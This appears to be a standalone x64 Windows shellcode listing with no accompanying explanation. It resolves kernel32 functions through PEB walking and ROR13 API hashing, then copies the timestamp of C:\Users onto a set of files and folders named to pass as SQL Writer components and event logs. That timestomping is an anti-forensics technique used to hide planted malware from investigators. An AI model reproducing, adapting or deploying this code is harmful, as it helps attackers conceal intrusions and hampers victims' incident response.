start:
    cld
    push rbp
    push rbx
    push rdi
    push rsi
    push r12
    push r13
    push r14
    push r15
    mov rbp, rsp
    sub rsp, 512
    and rsp, 0xFFFFFFFFFFFFFFF0

resolve_kernel32:
    mov rcx, 0x60
    mov r8, qword ptr gs:[rcx]
    mov rdi, [r8 + 0x18]
    mov rdi, [rdi + 0x30]

search_kernel32:
    mov rbx, [rdi + 0x10]
    mov rsi, [rdi + 0x40]
    mov rdi, [rdi]

    cmp byte ptr [rsi + 24], 0
    jne search_kernel32

    mov dl, 0x4b
    cmp byte ptr [rsi], dl
    jne search_kernel32

    mov r12, rbx

    mov rcx, r12
    mov r8d, 0x7c0017a5
    call lookup_api
    mov [rbp - 8], rax

    mov rcx, r12
    mov r8d, 0xe1159bad
    call lookup_api
    mov [rbp - 16], rax

    mov rcx, r12
    mov r8d, 0xe1159bb0
    call lookup_api
    mov [rbp - 24], rax

    mov rcx, r12
    mov r8d, 0x0ffd97fb
    call lookup_api
    mov [rbp - 32], rax

    mov rax, [rbp - 8]
    test rax, rax
    jz done
    mov rax, [rbp - 16]
    test rax, rax
    jz done
    mov rax, [rbp - 24]
    test rax, rax
    jz done
    mov rax, [rbp - 32]
    test rax, rax
    jz done

read_reference:
    mov rax, 0x73726573555c3a43
    mov [rbp - 256], rax
    mov byte ptr [rbp - 248], 0

    lea rcx, [rbp - 256]
    mov edx, 0x80000000
    mov r8d, 7
    xor r9, r9
    sub rsp, 64
    mov qword ptr [rsp + 32], 3
    mov eax, 0x02000080
    mov qword ptr [rsp + 40], rax
    mov qword ptr [rsp + 48], 0
    call [rbp - 8]
    add rsp, 64

    cmp rax, -1
    je done

    mov [rbp - 344], rax
    mov rcx, rax
    lea rdx, [rbp - 320]
    lea r8, [rbp - 328]
    lea r9, [rbp - 336]
    sub rsp, 32
    call [rbp - 16]
    add rsp, 32
    test eax, eax
    jz ref_close_bad

    mov rcx, [rbp - 344]
    sub rsp, 32
    call [rbp - 32]
    add rsp, 32
    jmp stomp_events_dir

ref_close_bad:
    mov rcx, [rbp - 344]
    sub rsp, 32
    call [rbp - 32]
    add rsp, 32
    jmp done

stomp_events_dir:
    mov rax, 0x72676f72505c3a43
    mov [rbp - 256], rax
    mov rax, 0x455c617461446d61
    mov [rbp - 248], rax
    mov eax, 0x746e6576
    mov [rbp - 240], eax
    mov byte ptr [rbp - 236], 0x73
    mov byte ptr [rbp - 235], 0
    call stomp_dir

stomp_resources_writer:
    mov rax, 0x6f646e69575c3a43
    mov [rbp - 256], rax
    mov rax, 0x756f7365525c7377
    mov [rbp - 248], rax
    mov rax, 0x6c71735c73656372
    mov [rbp - 240], rax
    mov rax, 0x652e726574697277
    mov [rbp - 232], rax
    mov word ptr [rbp - 224], 0x6578
    mov byte ptr [rbp - 222], 0
    call stomp_file

stomp_resources_dll:
    mov rax, 0x6f646e69575c3a43
    mov [rbp - 256], rax
    mov rax, 0x756f7365525c7377
    mov [rbp - 248], rax
    mov rax, 0x7263765c73656372
    mov [rbp - 240], rax
    mov rax, 0x3431656d69746e75
    mov [rbp - 232], rax
    mov eax, 0x6c642e30
    mov [rbp - 224], eax
    mov byte ptr [rbp - 220], 0x6c
    mov byte ptr [rbp - 219], 0
    call stomp_file

stomp_config_ini:
    mov rax, 0x6f646e69575c3a43
    mov [rbp - 256], rax
    mov rax, 0x756f7365525c7377
    mov [rbp - 248], rax
    mov rax, 0x6c71535c73656372
    mov [rbp - 240], rax
    mov rax, 0x6f43726574697257
    mov [rbp - 232], rax
    mov rax, 0x696e692e6769666e
    mov [rbp - 224], rax
    mov byte ptr [rbp - 216], 0
    call stomp_file

stomp_logger_txt:
    mov rax, 0x6f646e69575c3a43
    mov [rbp - 256], rax
    mov rax, 0x756f7365525c7377
    mov [rbp - 248], rax
    mov rax, 0x6c71535c73656372
    mov [rbp - 240], rax
    mov rax, 0x6f4c726574697257
    mov [rbp - 232], rax
    mov rax, 0x7478742e72656767
    mov [rbp - 224], rax
    mov byte ptr [rbp - 216], 0
    call stomp_file

stomp_resources_dir:
    mov rax, 0x6f646e69575c3a43
    mov [rbp - 256], rax
    mov rax, 0x756f7365525c7377
    mov [rbp - 248], rax
    mov eax, 0x73656372
    mov [rbp - 240], eax
    mov byte ptr [rbp - 236], 0
    call stomp_dir

stomp_jobs:
    mov rax, 0x72676f72505c3a43
    mov [rbp - 256], rax
    mov rax, 0x455c617461446d61
    mov [rbp - 248], rax
    mov rax, 0x6f4a5c73746e6576
    mov [rbp - 240], rax
    mov eax, 0x652e7362
    mov [rbp - 232], eax
    mov word ptr [rbp - 228], 0x7476
    mov byte ptr [rbp - 226], 0
    call stomp_file

stomp_logs_evt:
    mov rax, 0x72676f72505c3a43
    mov [rbp - 256], rax
    mov rax, 0x455c617461446d61
    mov [rbp - 248], rax
    mov rax, 0x6f4c5c73746e6576
    mov [rbp - 240], rax
    mov eax, 0x652e7367
    mov [rbp - 232], eax
    mov word ptr [rbp - 228], 0x7476
    mov byte ptr [rbp - 226], 0
    call stomp_file

stomp_errors:
    mov rax, 0x72676f72505c3a43
    mov [rbp - 256], rax
    mov rax, 0x455c617461446d61
    mov [rbp - 248], rax
    mov rax, 0x72455c73746e6576
    mov [rbp - 240], rax
    mov rax, 0x7476652e73726f72
    mov [rbp - 232], rax
    mov byte ptr [rbp - 224], 0
    call stomp_file

done:
    mov rsp, rbp
    pop r15
    pop r14
    pop r13
    pop r12
    pop rsi
    pop rdi
    pop rbx
    pop rbp
    ret

stomp_file:
    lea rcx, [rbp - 256]
    mov edx, 0x100
    mov r8d, 7
    xor r9, r9
    sub rsp, 56
    mov qword ptr [rsp + 32], 3
    mov eax, 0x80
    mov qword ptr [rsp + 40], rax
    mov qword ptr [rsp + 48], 0
    call [rbp - 8]
    add rsp, 56
    jmp stomp_after_open

stomp_dir:
    lea rcx, [rbp - 256]
    mov edx, 0x100
    mov r8d, 7
    xor r9, r9
    sub rsp, 56
    mov qword ptr [rsp + 32], 3
    mov eax, 0x02000080
    mov qword ptr [rsp + 40], rax
    mov qword ptr [rsp + 48], 0
    call [rbp - 8]
    add rsp, 56

stomp_after_open:
    cmp rax, -1
    je stomp_skip

    mov [rbp - 344], rax
    mov rcx, rax
    xor edx, edx
    xor r8, r8
    lea r9, [rbp - 336]
    sub rsp, 40
    call [rbp - 24]
    add rsp, 40

    mov rcx, [rbp - 344]
    sub rsp, 40
    call [rbp - 32]
    add rsp, 40

stomp_skip:
    ret

lookup_api:
    push rbx
    push rdi
    push rsi
    push r12

    mov rbx, rcx
    mov eax, [rbx + 0x3C]
    mov edi, [rbx + rax + 0x88]
    add rdi, rbx

    mov ecx, [rdi + 0x18]
    mov eax, [rdi + 0x20]
    add rax, rbx
    mov r12, rax

lookup_loop:
    jecxz lookup_fail
    dec ecx

    mov esi, [r12 + rcx * 4]
    add rsi, rbx

    xor eax, eax
    xor edx, edx
calc_hash:
    lodsb
    test al, al
    jz check_hash
    ror edx, 13
    add edx, eax
    jmp calc_hash

check_hash:
    cmp edx, r8d
    jne lookup_loop

    mov eax, [rdi + 0x24]
    add rax, rbx
    movzx ecx, word ptr [rax + rcx * 2]

    mov eax, [rdi + 0x1C]
    add rax, rbx
    mov eax, [rax + rcx * 4]
    add rax, rbx

    pop r12
    pop rsi
    pop rdi
    pop rbx
    ret

lookup_fail:
    xor rax, rax
    pop r12
    pop rsi
    pop rdi
    pop rbx
    ret
